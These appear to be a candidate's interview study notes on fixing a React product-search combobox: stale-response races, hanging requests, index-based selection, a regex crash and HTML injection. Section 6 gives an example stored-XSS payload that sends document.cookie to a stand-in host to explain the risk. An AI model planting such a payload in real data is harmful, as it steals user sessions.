# clinton:: okada:: search: interview notes

Study notes for the follow-up call. Temporary: remove this file from the repository before submitting.

Line references marked `starter:` point at the original `3295e4a` code. Everything else refers to the current code.

---

## 1. The 60-second pitch

The component works in the happy path and breaks in four ways that matter:

1. A slower earlier search can overwrite a newer one, so the field says "road" while the list shows "okada::" results.
2. The chosen okada:: is stored as a row number, so a later search can silently change what the user picked.
3. A search that fails or never answers leaves the spinner running forever, with no way to recover.
4. Typing a bracket crashes the page, and product names are injected as raw HTML.

What I changed: each search is now owned by TanStack Query keyed on the query text, so only the current query's results can be displayed. Every request has a 5-second deadline and a Try again button. The chosen product is stored as an object. Names render as text with the match wrapped in `<mark>`. The picker is a proper combobox with a complete keyboard flow. The tests run against the real mock API with randomness controlled.

---

## 2. Short answers to clinton::'s four questions

**What makes it unready for production?** A slower older search can overwrite newer results, a failed or hanging request leaves it loading forever, and the selected okada:: is a row index that can point at a different product after the next search. Typing punctuation crashes the page, product names are injected as HTML, the keyboard flow is incomplete, and a broad search renders 5,000 rows.

**What must ship and what can wait?** Ship: only the current search can update the list, recovery from failure and hang, stable selection, safe rendering, the keyboard flow, and the result cap (the API already supports a limit). Defer: pagination, caching strategy, a shared component API, and URL sync.

**What would you change?** Replace the hand-rolled effect with TanStack Query; add a deadline and a retry; store the chosen product rather than its position; highlight matches as React text; use a labelled combobox with a listbox.

**What goes in NOTES.md?** What I found, what I prioritised and shipped, which commands I actually ran, what I deferred and why, the linting plan, open product questions, AI use, and real elapsed time.

---

## 3. Starter issues by priority

### P0: wrong product, stuck user, or a security hole

- **A slower older search overwrites a newer one** (`starter:25-38`). Every request wrote the same state with no check that it was still the current query. Latency grows with the match count (`+ matches * 0.18 ms`), so a broad query genuinely does finish later than a narrow one typed after it.
- **The spinner never stops on failure** (`starter:33`). `setLoading(false)` is only in the success path, and there was no `.finally()`. So the error message appears while the spinner keeps spinning. Worse: about 3% of calls never settle at all, so no `.then`, `.catch` or `.finally` would ever run.
- **The selected okada:: is a row number** (`starter:23, 57`). `selectedIndex` is resolved against the latest list on every render. Pick City okada:: at row 0, search something else, and row 0 is now a different okada::. If the new list is empty, the selection disappears.
- **Typing `[` crashes the page** (`starter:7`). `new RegExp(query, 'gi')` compiles user input as a regular expression. I verified in Node: `[` throws "Unterminated character class", `(` throws "Unterminated group", `+` throws "Nothing to repeat". The throw happens during render with no error boundary, so the page goes blank. The catalogue genuinely contains `[Clearance]`, `(4 A)` and `+ Charger`.
- **Product names injected as HTML** (`starter:97-101`). `dangerouslySetInnerHTML` with backend text. See section 6 for the exploit.

### P1: some users cannot finish, or it feels broken

- **Incomplete keyboard flow** (`starter:40-50`): ArrowDown runs past the last row; ArrowUp goes to -2 and beyond; neither calls `preventDefault`, so the text cursor also jumps; Enter with nothing highlighted stores -1; Escape does nothing; the highlighted row is never scrolled into view; the input has no label.
- **`role="grid"` with no connection to the input** (`starter:87-115`). A grid promises left/right cell navigation that does not exist, and nothing tells a screen reader which row is active.
- **5,000 rows and hover lag** (`starter:29, 94`). No `limit` was passed, so an empty query returned the whole catalogue. `onMouseEnter` set state on every hover, re-rendering the entire list.

### P2: latent bugs and code health

- `key={i}` (`starter:88-90`) ties React's DOM reuse to position, so row 0's node and its 150 ms transition get reused for a different product.
- A new `Intl.NumberFormat` was built on every price render (`starter:11-13`).
- `document.getElementById('root')!` in `main.tsx` turns a missing element into React's vague "Target container is not a DOM element".
- The 100 ms blur timer (`starter:72-73`) made click selection depend on timing.
- The only test stubbed the API to return nothing and asserted a placeholder. It could never fail for any real bug.

### Not actually problems (worth saying out loud)

- **Two `setState` calls in one `onChange`.** React batches them into a single render, and setting `open` to `true` when it is already `true` is skipped.
- **`useCallback` on the handlers.** It only helps when a function is passed to a `memo` child or into a dependency array. These all go to plain DOM elements.
- **try/catch around `formatPrice`.** `Intl.NumberFormat#format` does not throw for numbers; a bad value renders `€NaN`. The constructor could only throw on an invalid locale or currency, and both are constants.

---

## 4. What changed, file by file

| File | What it does |
|---|---|
| `useProductSearch.ts` | New. Wraps `searchProducts` in TanStack Query keyed on the query text. Enforces a 5 s deadline, passes `limit: 30`, validates the response, and sets `retry: false`. |
| `isSearchResponse.ts` | New. Hand-written type guards for the response shape. A stopgap: see Runtime validation under deferred work. |
| `HighlightedName.tsx` | New. Finds the match with `indexOf` and renders before, `<mark>`, after. No regex, no HTML. |
| `SearchErrorBoundary.tsx` | New. Class boundary around the widget so a render crash does not blank the page. |
| `ProductSearch.tsx` | Rewritten around four pieces of state: `input`, `open`, `activeIndex`, `selected`. Combobox markup, clamped keyboard handling, stable keys, one shared formatter. |
| `main.tsx` | Explicit error if `#root` is missing; adds `QueryClientProvider`. |
| `App.tsx` | Wraps the search in the error boundary. |
| `test-setup.ts` | Stubs `scrollIntoView`, which jsdom does not implement. |
| `styles.css` | `:focus-visible` outlines, a screen-reader-only class, CSS `:hover`, and reduced-motion handling for the spinner. |
| `package-lock.json` | `npm i` wrote private registry URLs; pointed back at `registry.npmjs.org` so a fresh `npm install` works. |

Deleted: `productSearchRequest.ts` and `productSearchText.ts`, both replaced by the hooks above.

---

## 5. Facts worth remembering

**The mock API** (`src/api/searchProducts.ts`, unchanged):

- Roughly 3% of calls never answer, about 8% reject with a 500, the rest succeed.
- Latency is `120 + random * 300 + min(matches, 5000) * 0.18` ms, so broad queries are genuinely slower.
- `limit` caps `items`; `total` always reports every match.
- Matching is a case-insensitive `includes` on `name` only, not category.
- Aborting always rejects with a `DOMException` named `AbortError`, whether it was a cancellation or our deadline. That is why the timeout is tracked with our own flag.
- Results come back in catalogue order. Stable, but not ranked by relevance.

**The catalogue** (`src/api/products.ts`): 5,000 products, generated from a fixed seed so everyone sees the same data. The last six are legacy ERP rows containing `<`, `>`, `[`, `]`, `(`, `)`, `+` and `"`. Prices are in cents. `en-DE` formats 129900 as `€1,299.00`.

**TanStack settings that override its defaults:**

- `retry: false`. Its default is 3 retries with backoff, which would delay the error message by several seconds.
- `refetchOnWindowFocus: false`. Avoids a surprise refetch when the user tabs back.
- `staleTime: 30_000`. Re-typing a recent query shows cached results instantly.

**The hover lag fix, tied to the code that fixed it:**

1. Removed `onMouseEnter={() => setActiveIndex(i)}`; hover is now CSS `.result:hover` in `styles.css`, so it causes zero React renders.
2. Added `limit: SEARCH_LIMIT` (30), so 30 rows render instead of 5,000.
3. Moved `priceFormatter` to module scope; one formatter instead of one per price.

---

## 6. Plain explanations

**Why the regex crashed.** `new RegExp(query, 'gi')` treats typed characters as regex syntax. `g` means find every match, `i` means ignore case. An unmatched `[` or `(` is invalid syntax and throws, and `.` would match any character rather than a literal dot.

**The XSS risk.** `dangerouslySetInnerHTML` renders a string as real HTML. `product.name` comes from the backend or an ERP import. If a name ever contained `<img src=x onerror="fetch('//evil.example?c='+document.cookie)">`, that JavaScript would run in the session of every employee who searched for it. This is stored XSS: planted once, served to everyone. Anyone able to write catalogue data could do it, such as a supplier import, a CSV upload, or a compromised admin. In a leasing portal that means stolen sessions, leasing requests submitted on someone's behalf, and access to personal and salary data. It already broke without any attacker: `Brake Pads <Type B01S>` was parsed as a tag, so that part of the name vanished from the screen.

**`HighlightedName` in one sentence.** Find where the query appears in the name, cut the name into before, match and after, and let React render all three as text.

**`aria-activedescendant`.** Set on the focused input, its value is the `id` of the highlighted option. Real focus stays in the input so the user can keep typing, while the screen reader announces the highlighted option. The browser does not scroll to it, which is why the code calls `scrollIntoView` itself.

**Functional updates.** `setActiveIndex(i => Math.min(i + 1, last))` reads the value React is about to apply. Reading `activeIndex` directly gives a snapshot from the last render, so two updates before the next render would both read the same old value.

**When `useCallback` would matter.** Only when a function is passed to a `memo` child or used in a dependency array. If the result rows were extracted into `memo(ResultOption)`, `select` would be the one candidate. Today, none.

**Discriminated union.** A type where one field names the case, like `{ status: 'success' } | { status: 'error' }`. Checking that field narrows the type. The point is to make impossible states unrepresentable, such as loading and error at the same time.

**React key vs selection.** A key tells React which rendered row corresponds to which item across renders. Selection is application state: which okada:: the user chose. Both need stable identity, which is why both use `product.id`. Names cannot be identifiers, because generated variants can repeat.

**Why a deadline.** Around 3% of calls never answer, and `fetch` has no default timeout either. Without a deadline the UI shows "Searching…" forever and the Try again button never appears.

**Why TanStack removes the stale-result check.** Results are cached per query key. `useQuery('road')` can only ever return `road` data, so a late `okada::` response has nowhere to land. The hand-written version needed an explicit check that the response still matched the current query.

**What an error boundary catches.** Only errors thrown while rendering, not rejected promises. Network failures stay as the inline "Search failed" message. The boundary is there for the case where bad data makes the render itself throw.

---

## 7. Decisions and their alternatives

| Decision | Why | Alternative |
|---|---|---|
| TanStack Query | Removes four pieces of state, the effect, the cancellation wiring and the stale-result check; gives caching and `refetch` for free | A hand-written effect with a request counter. Fine, but more code to get right, and it was the source of the original bug |
| No debounce yet | Correctness comes from query keys and cancellation, not from sending fewer requests. Adding one is a tuning step that needs traffic data | Debounce at around 250 ms. It cuts requests while typing but cannot decide which one finishes first |
| Highlight with `indexOf` | No regex, so nothing to escape and nothing to crash; matches the backend's `includes` exactly | No highlight at all (smallest safe fix), or DOMPurify (adds a dependency and keeps a risky API) |
| Combobox plus listbox | A text field with suggestions where each row has one action | `<datalist>` cannot show price or stock and filters on its own; `<select>` cannot be typed into; a list of buttons adds a tab stop per row |
| Store the product object | The selection survives results changing or disappearing | Store the ID and look it up. Better if stock and price must stay live, but it needs a source outside the search results |
| Local state, not the URL | The component is meant for several pages; two instances would fight over `?q=`, and there is no router | Expose `value`/`onChange` props so a page that wants URL sync can own it |
| Inline error plus a boundary | Network errors are expected and belong inline with a retry; the boundary is for an unexpected render crash | Boundary only. It cannot catch promise rejections, so the user would get nothing |
| 5-second deadline | Long enough for the slowest legitimate response, around 1.3 s | Tune from real latency data; this is a placeholder |
| Cap of 30 | The API already supports `limit`; bounds payload and DOM | Show the full total alongside so users know to refine, which is what the status line does |
| Real API in tests | Proves the feature against actual behaviour and data | MSW cannot help here: `searchProducts` is a direct function call, not HTTP, so there is no request to intercept |

---

## 8. Testing

All seven tests call the real `searchProducts` and the real catalogue. There is no `vi.mock`, no hand-built promise, and no `fireEvent`. Assertions only check what a user can see, queried by role and accessible name.

| Test | What it would catch |
|---|---|
| Only the latest query's results show | A slower older search overwriting a newer one, or stale options staying clickable while a search runs |
| The selection survives a new search | The row-index bug changing the chosen okada:: |
| A hanging search times out and retries | The endless spinner; also checks the retry returns focus to the input |
| A server error shows instead of loading forever | The missing `.finally()`; an error appearing next to a live spinner |
| Keyboard navigation | Running past either end, Escape doing nothing, focus leaving the input, the missing `aria-activedescendant` |
| Brackets and angle brackets are plain text | The regex crash and the HTML injection, using the real legacy product names |
| Pointer selection and focus leaving | A click lost to the blur timer, and the list staying open after Tab |

**How randomness is controlled.** The mock draws `Math.random` for the outcome, so `vi.spyOn(Math, 'random')` fixes it: `0.5` succeeds, `0.05` returns a 500, `0.01` hangs. Deterministic without mocking the module.

**Waiting on the loader, not on milliseconds.** Every test waits with `waitForElementToBeRemoved(() => screen.queryByRole('progressbar', { name: 'Searching' }))`. The spinner carries `role="progressbar"`, which is the ARIA role for "busy, progress unknown" when there is no `aria-valuenow`. It only exists while loading, so it is genuinely added and removed; the always-mounted `role="status"` region could not be used this way. The only hard-coded time left is the 5-second deadline, where the jump is the point of the test.

**The Jest timer shim in `test-setup.ts`.** Testing Library only advances fake timers when it finds a global `jest` object, so the setup file defines one that forwards to `vi.advanceTimersByTime`, and raises `asyncUtilTimeout` to 6000 so the deadline test fits. Without it the async utilities would wait on the real clock and time out. Time is now fully controlled: the whole suite runs in about three seconds.

**The test I dropped.** The original patch asserted that unmounting aborts the request. The user cannot see it, it checked `signal.aborted` rather than behaviour, and with TanStack it would be testing the library.

**What is still unverified.** jsdom has no layout engine, no real focus rules and no scrolling. Real keyboard focus across browsers, touch, viewport scrolling, forced colours and actual screen-reader speech need a Playwright pass plus a manual VoiceOver or NVDA check.

---

## 9. Follow-up question bank

### Async, state and recovery

| Question | Answer |
|---|---|
| What was flaky, and how would you prove it? | The code assumed the newest response belongs to the newest query. I can prove it by typing a broad query then a narrow one; the broad one is genuinely slower because latency scales with match count. |
| Why is `catch` not enough? | A rejection reaches `catch`. A request that never settles reaches nothing, so the client needs its own deadline. |
| Why both cancellation and query keys? | Cancelling stops wasted work. Keying by query means a late response has nowhere to land even if cancellation is ignored. |
| How does the deadline work with TanStack? | TanStack has no timeout option. Inside `queryFn` I combine its signal with a 5 s timer and rethrow as `SearchTimeoutError`, so the UI can distinguish "timed out" from "failed". |
| What if the backend ignored abort? | The query key still protects the UI. Cancellation is about saving work, not correctness. |
| Should it search on every keystroke? | Today it does, and that is safe because superseded requests are cancelled and cannot land. A debounce of around 250 ms is the next step, sized from real traffic and latency data. |
| Why `retry: false`? | TanStack retries 3 times with backoff by default, which would delay the error by several seconds. An explicit Try again is clearer for a search box. |
| Why no cache tuning? | `staleTime` is 30 s so re-typing is instant. Anything more needs real usage data. |
| How does Strict Mode affect this? | It double-invokes effects in development. TanStack owns the request lifecycle and the one remaining effect only scrolls the active option, so both survive it. |
| Would you retry automatically? | Not first. If telemetry showed transient failures were common I would add a small bounded backoff and stop as soon as the user types. |

### Selection, keyboard and accessibility

| Question | Answer |
|---|---|
| Why is a key different from selection state? | A key maps a rendered row to an item across renders; selection is which okada:: the user chose. Both need stable IDs. |
| Can two products share a name? | Yes, the generated catalogue repeats names, so names cannot be identifiers. |
| Why store the product rather than the ID? | It keeps the summary correct when results change or disappear. If stock or price must stay live, keep the ID and look it up from an authoritative source. |
| Where is DOM focus during arrow keys? | On the input, so typing continues to work. `aria-activedescendant` points at the highlighted option. |
| Why scroll manually? | The browser only scrolls to real focus. Since focus never leaves the input, the component scrolls the active option itself. |
| What should Enter do inside a form? | Select when an option is highlighted and prevent submission; otherwise leave the form's normal behaviour alone. |
| What about Japanese or Chinese input? | While `isComposing` is true, Enter and arrows belong to the IME candidate list, so the handler returns early. |
| How does the panel close? | A wrapper `onBlur` checks whether the next focused element is still inside, so moving to Try again keeps it open and tabbing away closes it. |
| Why not a 100 ms blur delay? | It makes selection a race. `onMouseDown` with `preventDefault` keeps focus in the input, so the click always lands. |
| How are loading and errors announced? | A permanently mounted `role="status"` region whose text changes. Real announcements still need a screen-reader check. |
| What if two instances are on one page? | `useId` namespaces the input, listbox and option IDs, and all state is local. |

### Rendering, performance and tooling

| Question | Answer |
|---|---|
| Why do brackets matter? | They are ordinary catalogue text. As regex they are syntax errors, and as HTML they disappear. |
| Why is escaping the regex only half a fix? | Escaping fixes how the query is interpreted. Rendering React nodes fixes what the browser does with the name. Different boundaries. |
| Could you sanitise instead? | Only if the UI genuinely needed rich HTML. This one needs text and a `<mark>`, so composing elements is simpler and safer. |
| Does a cap of 30 make the backend faster? | No. It bounds payload and DOM. This mock still matches the full catalogue before slicing. |
| Why validate the response if TypeScript types it? | Types vanish at runtime, so the guard turns a contract change into a normal error instead of a crash. It is deliberately minimal: hand-written guards drift from the type and cannot say which field failed, so at work I would generate validators from the API contract and report failures to error tracking. |
| Why not MSW? | There is no HTTP request to intercept. If this became a real `fetch` client, MSW would be the right layer. |
| What linting would you add? | oxlint with its React, hooks, jsx-a11y and Vitest rules, plus oxfmt, with lint, types and tests in CI. Biome is the comparable alternative. |
| Do you need Playwright? | For focus, scroll, touch and forced colours, yes. The component tests cover logic and semantics. |
| What would meaningful commits look like? | One per concern: provider and root guard, tests, fetching, selection, rendering, accessibility, boundary, notes. |
| What would you measure after release? | Latency, timeout and retry rates, abandonment after a failed search, and whether users find what they need inside the capped list. |

---

## 10. Senior versus staff answer

**A senior engineer's answer** is scoped to the component:

- Names the release blockers and orders them by user impact.
- Fixes them with tests that fail on the real bugs.
- Chooses a library and explains the trade-off.
- Writes down what was deferred and the condition for revisiting it.
- Can defend every line in review.

**A staff engineer's answer** adds the system around it:

- Asks how this reached "ready for go-live" with a fake test, no lint and no CI; that is a process gap, not a code one.
- Treats the component as shared infrastructure: a portal-wide fetching standard rather than one-off code, and a headless combobox rather than a hand-built one.
- Pushes for a response contract with the backend, since the frontend currently guesses the shape.
- Sets the deadline from a real latency target, not a guess, and asks for metrics.
- Frames go-live as a risk decision with named owners, rather than a checklist.

---

## 11. Deferred work and next steps

- **Debounce.** Around 250 ms, to cut requests while typing. Deliberately left out: superseded requests are already cancelled and cannot change the UI, so this is tuning, not correctness, and the delay should be sized from real traffic.
- **Runtime validation.** The guards in `isSearchResponse.ts` are hand-maintained, so they can drift from `Product` in `types.ts`, and a failure only reports a boolean, never which field was wrong. Long term, generate types and validators from the API contract (OpenAPI) so the backend owns the shape, or use a schema library (Zod, Valibot) and infer the type from the schema so the two cannot disagree. Either way a validation failure should reach error tracking: today it surfaces as "Search failed" and tells nobody that the contract broke.
- **Linting and CI.** oxlint plus oxfmt, with lint, typecheck and tests in CI. Not set up; the brief makes it optional.
- **Browser testing.** Playwright for focus, scroll, touch and forced colours, plus a manual screen-reader pass.
- **Pagination.** Needs a guaranteed stable order and a cursor or offset from the backend. Today a wanted okada:: can sit outside the first 30 of 5,000 matches.
- **Reuse props.** `onSelect`, a controlled `selected`, and a configurable label, once the calling pages are known.
- **URL sync.** Through those props, owned by the host page.
- **A real HTTP client.** axios with `timeout` and `signal`, or `fetch` with `AbortSignal.any([signal, AbortSignal.timeout(5000)])`, which needs no dependency. MSW would then be the right test layer.
- **Known gap.** A mouse-hovered row and a keyboard-highlighted row can both look highlighted at once.

---

## 12. Open questions

**For product:**

- Can out-of-stock items be selected? Today they can, and they are only labelled.
- Should the chosen okada:: stay selected when someone edits the query? Today it does.
- Is showing the first 30 of a broad search acceptable?
- Should prices use `de-DE` (`1.299,00 €`) rather than `en-DE` (`€1,299.00`)?

**For backend:**

- Is the result order guaranteed stable, and is it ranked by relevance? Pagination depends on this.
- Can we page beyond the cap, by cursor or offset?
- What is the realistic response-time target? The 5-second deadline is currently a guess.
- Is the response shape guaranteed, and will changes be versioned?

---

## 13. Submission checklist

- [ ] Create a clean branch from `master` with step-by-step commits.
- [ ] Delete the remote `patch-branch`: `git push origin --delete patch-branch`.
- [ ] Remove this file from the repository.
- [ ] Write `NOTES.md` in your own words.
- [ ] Run `npm test`, `npm run typecheck` and `npm run build` and record the results.
- [ ] Confirm the repository stays private and the ZIP excludes `node_modules`.

---

## 14. NOTES.md draft

Raw material, not an answer sheet. The brief says you must be able to explain every line, and the follow-up call is a walkthrough. Cut anything you cannot defend out loud.

### Issues found

**Blocking**

- Races: every keystroke starts a search and whichever response lands last wins. With the mock API's variable latency a stale response routinely overwrites a newer one, so you see results for a query you have already edited. This is the "feels flaky" in the QA report.
- The spinner never clears on failure: `setLoading(false)` only runs on the success path, so one failed search leaves the component spinning forever.
- Selection is stored as a row index into the current result list. The list changes under it, so the index now points at a different okada::. On a leasing portal this is the worst bug here: the user confirms a okada:: they did not pick.
- `new RegExp(query)` on raw user input. Typing `[` or `(` throws and takes the page down, and the catalogue genuinely contains `[Clearance]`, `(4 A)` and `+ Charger`, so users will type those characters.
- Product names are injected with `dangerouslySetInnerHTML`. Names come from the backend, so any markup in the catalogue executes in the user's session. Stored XSS.

**Important**

- Keyboard flow is half-built: arrows move but are not clamped, there is no Escape, no Enter-to-select and no `aria-activedescendant`, so the active option is invisible to a screen reader.
- The result list is a `role="grid"`, which tells assistive tech this is a spreadsheet. It is a combobox with a listbox popup.
- No `limit`, so a broad query renders up to 5,000 rows and the hover styling makes scrolling crawl.

**Minor**

- `key={i}` on a list that reorders.
- A new `Intl.NumberFormat` per price, constructed on every render.
- `document.getElementById('root')!` turns a missing element into a confusing null-deref.
- A 100 ms blur timer racing the click handler.
- The only test asserts the placeholder text.

### Prioritisation

I ordered by what reaches the customer, not by effort.

1. Wrong okada:: and stuck spinner first. Both are silent: nothing on screen says anything is wrong, and the wrong-okada:: one ends in a signed leasing contract.
2. The regex crash and the XSS next. Both have a real trigger in the existing catalogue data, but at least the crash is visible when it happens.
3. Keyboard and screen-reader completion after that. This is an employee benefits portal, so accessibility is likely a procurement requirement, but a half-working keyboard flow is a degraded experience rather than a wrong outcome.
4. The `limit` cap came along with the data-layer rewrite because the API already supports it, so capping at 30 cost nothing.

### What I implemented

- **One owned request per query.** `useProductSearch` wraps `searchProducts` in TanStack Query, keyed on the trimmed query. A superseded request is aborted through the query's `signal`, and results can no longer arrive out of order because each query key owns its own cache entry. I added the library rather than hand-rolling it: cancellation, caching and the error and loading states are the bulk of this fix, and I would not want a bespoke version of that in a component that is about to be reused on several pages.
- **A five second deadline.** The API can hang indefinitely. A local `AbortController` is tripped by a timer and composed with the query signal, and a flag distinguishes "we gave up" from "you typed something else", so the timeout gets its own message. `retry: false` plus an explicit Try again button, because silently retrying a search the user may have moved on from wastes a request and delays the error.
- **Selection stores the product, not the index.** `useState<Product | null>`, rows keyed by `product.id`. The selection now survives any change to the result list.
- **Highlighting without regex or HTML.** `HighlightedName` does a case-insensitive `indexOf` and renders three text nodes with a `<mark>`. No pattern compilation, so no crash on `[`, and no HTML parsing, so no injection.
- **A real combobox.** `role="combobox"` with `aria-expanded`, `aria-controls` and `aria-activedescendant`, a `role="listbox"` of `role="option"` rows, clamped arrow keys, Escape to close, Enter to select, and a `role="status"` live region announcing result counts and errors. The spinner is a `role="progressbar"`, which also gives the tests a semantic handle on the loading state.
- **An error boundary around the search** so a render failure degrades to a retry panel instead of blanking the page.
- **Seven tests** covering query-to-results, bracket input, selection survival, the error path, the retry, the timeout and the empty state. They run against the real mock API with `Math.random` pinned, so the latency and failure behaviour under test is the behaviour that ships.
- Minor: an explicit root-element check, a module-level price formatter, `limit: 30`, and focus-aware blur instead of the timer.

### What I deliberately left out

- **Debounce.** Cancellation fixed the correctness problem; debounce is a load optimisation on top. It needs a number I would want to pick against real latency data, and it interacts with the tests, so I would add it as its own change.
- **Runtime validation beyond a hand-written guard.** `isSearchResponse` is a stopgap. It is maintained by hand, so it will drift from the `Product` type, and it cannot say which field was wrong. The right version is a schema generated from the API contract, with failures reported to error tracking rather than only blocking the render - right now a backend change that breaks the shape is invisible to us and just looks like a failed search to the user.
- **Pagination or virtualisation.** Capping at 30 solves today's performance problem but hides results. Which one is correct depends on whether users are expected to browse or to search by name.
- **Making the component reusable.** It is about to be used on several pages, so it needs props for the selection callback and probably for filters. I did not guess at that API without knowing the other call sites.
- **URL-synced query state,** so a search can be shared or survive a reload.
- **Playwright and a real screen-reader pass.** The ARIA wiring is tested at the DOM level, which is not the same as verifying it in VoiceOver or NVDA.
- Double-occurrence highlighting: only the first match in a name is marked.

### Linting and tooling

Nothing set up; the brief makes it optional and I spent the time on the bugs. I would add oxlint and oxfmt - both are Rust-based and fast enough to run on every commit without anyone noticing - with `react-hooks` rules enabled, since a stale dependency array is exactly the class of bug that produced the race here. In CI: typecheck, lint and tests on every pull request, and a rule banning `dangerouslySetInnerHTML` outside an allowlist so the XSS cannot come back.

### Open questions for product / backend

- Should out-of-stock okada::s be selectable? They are currently rendered and clickable with only a badge to distinguish them.
- Does a selection survive the user editing the query afterwards? I kept it; clearing it is equally defensible.
- Is result order stable and is it ranked? If it is ranked, capping at 30 is fine; if it is arbitrary, capping is hiding results and we need pagination.
- What is the real latency target behind the five second deadline? I picked it to be clearly longer than the mock API's worst case, not from data.
- Prices are formatted `en-DE`. For a German leasing portal `de-DE` is probably correct, and that is a product decision about the portal's locale, not a code one.
- Is the response shape versioned, and is there a spec I can generate types and validation from?

### Use of AI tools

Used throughout, in Cursor. It reviewed the starter component and I worked through its findings against the code myself before accepting them, it drafted the implementation and the tests, and I used it to argue through decisions I was unsure about - whether to add TanStack Query at all, how to compose the timeout with the query's abort signal, and why MSW is not usable here (`searchProducts` is an in-process call, not HTTP, so there is nothing to intercept). I rejected several of its suggestions, including an extracted regex-splitting helper that was harder to read than the `indexOf` version that shipped. Every line in the diff is one I reviewed and can explain.

### Time spent

About 2 hours.

---

## 15. The three questions you will be pushed on

### "Why a library? A `useEffect` with an `AbortController` is twenty lines."

Concede the twenty lines, then move the argument to where it actually lives.

The hand-rolled version solves cancellation and nothing else. I would still be writing the loading and error state machine by hand, which is exactly where the original broke: `setLoading(false)` on the success path only. I would get no caching, so going back to a query I just ran refetches it. And this component is about to be reused on several pages, so that state machine gets copied or lifted, and the copy is where it rots.

The honest cost: one dependency, a provider at the root, and an API the next person has to know. For a single throwaway input I would hand-roll it. For a component with a stated reuse plan I would not.

If pushed harder on the dependency, the fallback is real: `fetch` with `AbortSignal.any([signal, AbortSignal.timeout(5000)])` needs no library at all. It does not apply here only because `searchProducts` is a function call, not HTTP.

### "Why five seconds?"

Say plainly that it is a guess, then show it is an informed one.

The mock API's worst case is roughly `120 + 300 + 5000 * 0.18` milliseconds, a little under a second, so five seconds is comfortably clear of a slow-but-working response and still well inside the point where a user has given up. The number is a named constant, `SEARCH_TIMEOUT_MS`, so changing it is a one-line change.

What I would actually want is the p99 from production and a product decision on how long someone should stare at a spinner before being offered a retry. That is one of my open questions. The thing I was not willing to ship is no deadline at all, because the API can hang forever and the user then has a spinner with no way out.

### "Why do the tests hit the real mock API instead of mocking it?"

Because there is nothing to intercept. `searchProducts` is an in-process function, not an HTTP request, so MSW has no seam. The alternative is `vi.mock`, which means asserting against my own stub: the test would pass even if the real API's timing, cancellation or error behaviour changed, which is precisely the behaviour that was broken here.

Instead I pin `Math.random`, which is the only non-determinism in the mock API, and control the outcome through it: 0.5 succeeds, 0.05 fails, 0.01 hangs. Fake timers keep the suite at about two seconds instead of fifteen.

The cost is honest: the tests know the API's failure thresholds, so if those constants change the tests change too. I would take that over a stub that cannot fail.

The one place a mocking layer would be right is the error boundary test, where I need a render to throw rather than a request to fail. And if `searchProducts` ever becomes a real HTTP call, MSW becomes the correct answer immediately.

---

## 16. Query errors and error boundaries

### What shipped

The search handles its own failures inline: `search.isError` becomes a message and a Try again button that calls `refetch()`. Separately, `ProductSearch` exports a wrapper that puts `SearchErrorBoundary` above the real component, because a boundary cannot catch an error thrown by the component it lives inside. That boundary is for render failures, not for failed requests.

### The feature you did not use

TanStack Query can route query errors to a boundary instead of into state.

- `throwOnError: true` on a query, or on `defaultOptions.queries` of the `QueryClient` in `main.tsx`, makes a failed query throw during render so the nearest boundary catches it.
- `useQueryErrorResetBoundary()` returns a `reset` function. Without it, the boundary's retry re-renders, reads the same cached error and throws again. You pass `reset` to the boundary's `onReset`, which would mean `SearchErrorBoundary` taking an `onReset` prop and calling it from its retry button.
- The same applies to mutations through `throwOnError` on `useMutation`.

Where each piece lives, if asked:

- Boolean or predicate: in `useProductSearch.ts` for this query only, or in `main.tsx` for every query.
- Reset wiring: in the exported wrapper at the bottom of `ProductSearch.tsx`.

### Why inline won here

Throwing unmounts the whole search subtree. The user loses the query they typed, the input loses focus, and the selected okada:: disappears - for a search that timed out, that is a worse outcome than one line of text and a button that keeps all three. A failed search is an expected state in this component's normal operation. The boundary is for the unexpected: a render bug, or data the inline path cannot represent.

### The answer that scores better than "I didn't"

Use a predicate rather than a boolean:

```ts
throwOnError: (error) => !(error instanceof SearchTimeoutError)
```

Expected failures stay inline, genuinely unexpected ones escalate to the boundary. With one `retry: false` query and two error shapes it buys very little, which is why it is not in the diff. It becomes the right shape as soon as there are mutations: a failed "add to leasing request" write is exactly the thing you want escalated rather than swallowed into a corner of the UI.

### The tension worth naming out loud

This is the opposite of the "handle loading and error through Suspense plus an Error Boundary only, no conditional fallbacks" rule used on page-level data. That rule is about a page whose content cannot render without its data. A search input is the case where inline handling genuinely wins, because the surrounding state is worth more than the consistency. Being able to draw that line is the point, not having applied the rule everywhere.
